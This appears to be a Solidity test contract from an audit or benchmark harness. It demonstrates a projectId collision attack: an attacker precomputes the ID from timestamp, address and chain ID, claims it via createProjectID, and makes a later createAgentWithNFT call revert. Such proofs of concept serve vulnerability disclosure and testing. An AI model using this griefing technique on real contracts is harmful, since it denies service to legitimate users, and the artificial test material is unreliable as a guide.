// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_190_L09_r1 is ExhibitHarness {
    MockERC721 nft;
    address attacker;
    bytes32 constant PROJ1 = keccak256("proj1");
    string constant PROPOSAL = "base64Proposal";
    string constant URL = "https://example.com";

    function _setupNft(address user) internal {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(user, 0);
        nft.mint(user, 1);
    }

    function _createAgentData(bytes32 pid, uint256 tokenId) internal pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            PROPOSAL,
            address(0),
            URL,
            tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        attacker = address(0xA11CE);
        _attacker(attacker);
        _setupNft(attacker);

        vm.prank(attacker);
        bool okBefore = _probe("nftAgentCreate", address(blueprint), _createAgentData(PROJ1, 0));
        assertTrue(okBefore, "first createAgentWithNFT should succeed");

        bytes32 collidingProjectId = keccak256(abi.encodePacked(block.timestamp, attacker, block.chainid));
        vm.prank(attacker);
        blueprint.createProjectID();

        vm.prank(attacker);
        bool okAfter = _probe("nftAgentCreate", address(blueprint), _createAgentData(collidingProjectId, 1));
        assertFalse(okAfter, "second createAgentWithNFT should revert due to projectId collision");
    }
}
